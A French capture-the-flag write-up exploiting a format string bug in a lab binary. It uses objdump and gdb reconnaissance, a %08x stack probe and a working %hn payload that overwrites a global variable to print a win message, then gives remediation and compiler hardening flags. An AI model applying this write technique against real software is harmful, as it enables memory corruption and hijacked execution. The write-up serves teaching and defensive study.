# ex09 — Format String → Code Execution Redirected!

## 🎯 Objectif
Affichez la ligne indiquant que le niveau est terminé :
```
code execution redirected! you win
```
en exploitant un bug de **chaîne de format** pour écrire dans la variable globale `target`.

---

## 🧭 Reconnaissance

### 1) Trouvez l'adresse cible
```bash
objdump -t ./bin | grep -i '\btarget\b'
```
Exemple tiré de cette exécution :
```
0804973c g     O .bss  00000004 target
```
> **Remarque :** dans notre charge utile finale, nous avons utilisé l'adresse que nous avons validée lors de l'exécution (voir ci-dessous). Si votre compilation diffère, fiez-vous toujours à la valeur que vous observez sur votre machine.

### 2) Confirmez la vulnérabilité
```bash
gdb -q ./bin
(gdb) break vuln
(gdb) run
(gdb) disassemble vuln
```

Points clés de `vuln` :
- Alloue un tampon de pile de **0x200** octets.
- Lit une ligne avec **`fgets`** dans ce tampon.
- Appelle directement **`printf(buf)`** → vulnérabilité classique de **chaîne de format**.
- La logique du programme utilise la valeur globale **`target`** pour décider d'afficher ou non le message de réussite.

---

## 🔎 Sonde de position dans la pile (où nos octets atterrissent dans les arguments `printf`)
Nous divulguons quelques « arguments » variadiques avec `%08x` jusqu'à ce que nous voyions notre marqueur `41414141` :
```bash
python -c "print('AAAA ' + ' %08x' * 20)" | ./bin
```
La sortie a affiché `41414141`, confirmant que notre entrée est lue comme des arguments `printf`.  
Cela nous permet soit (a) de parcourir la pile avec des `%x` répétés jusqu'à ce que le pointeur en ligne soit actuel, soit (b) d'utiliser des **paramètres positionnels** comme `%4$hn` une fois que nous connaissons l'index.

---

## 💥 Exploit (charge utile finale utilisée)

Nous plaçons l'**adresse de `target`** (little-endian) au début de notre entrée, puis utilisons une **largeur de champ** pour remplir le nombre de « caractères imprimés » jusqu'à la valeur souhaitée et l'écrivons avec `%hn` dans `target` :

```bash
python -c 'print "\x24\x97\x04\x08" + "%33968x%4$hn"' | ./bin
```

Explication :
- `\x24\x97\x04\x08` → l'**adresse de `target`** en **little-endian** (validée lors de l'exécution).
- `%33968x` → imprime **33968** caractères (0x84B0), contrôlant la valeur qui sera écrite.
- `%4$hn` → **écrit 2 octets** (demi-mot) égaux au nombre d'impressions actuel dans le **4e** argument `printf`, que nous avons configuré pour être notre adresse `target` en ligne.
- Résultat :
```
  code execution redirected! you win
  ```

Pourquoi `%hn` ? Cela évite d'avoir à imprimer d'énormes quantités pour un `%n` 32 bits complet et correspond aux binaires qui ne vérifient que les **16 bits inférieurs** (courants dans ces exercices).

---

## ✅ Ce que cela prouve
- Le programme traite les entrées de l'utilisateur comme une **chaîne de format** (`printf(buf)`).
- Nous pouvons **contrôler les écritures** vers des adresses mémoire arbitraires à l'aide des spécificateurs de la famille `%n`.
- En définissant `target` sur la valeur attendue par la branche de réussite, nous **redirigeons** l'exécution pour afficher le message de victoire.

---

## 🛡️ Remédiation
- N'utilisez jamais `printf(buf)` avec des données contrôlées par un attaquant. Utilisez un format fixe :
```c
  printf("%s", buf);  // ou fputs(buf, stdout); 
  ```
- Compilez avec des défenses :
```bash
gcc -Wformat -Wformat-security -D_FORTIFY_SOURCE=2 -O2       -fstack-protector-strong -fPIE -pie -Wl,-z,relro,-z,now -o bin fixed.c
  ```
- Envisager des mesures d'atténuation et d'audit à l'exécution pour l'utilisation de `%n`.

---

## 🧪 Récapitulatif des commandes
```bash
# identifier la symbole cible
objdump -t ./bin | grep -i '\btarget\b'

# inspecter dans gdb
gdb -q ./bin
(gdb) break vuln
(gdb) run
(gdb) disassemble vuln
(gdb) quit

# probe stack de détection
python -c "print('AAAA ' + ' %08x' * 20)" | ./bin

# exploit final (positionnel, écriture de 16 bits)
python -c 'print "\x24\x97\x04\x08" + "%33968x%4$hn"' | ./bin
```
**Statut :** ✅ Message de réussite affiché.
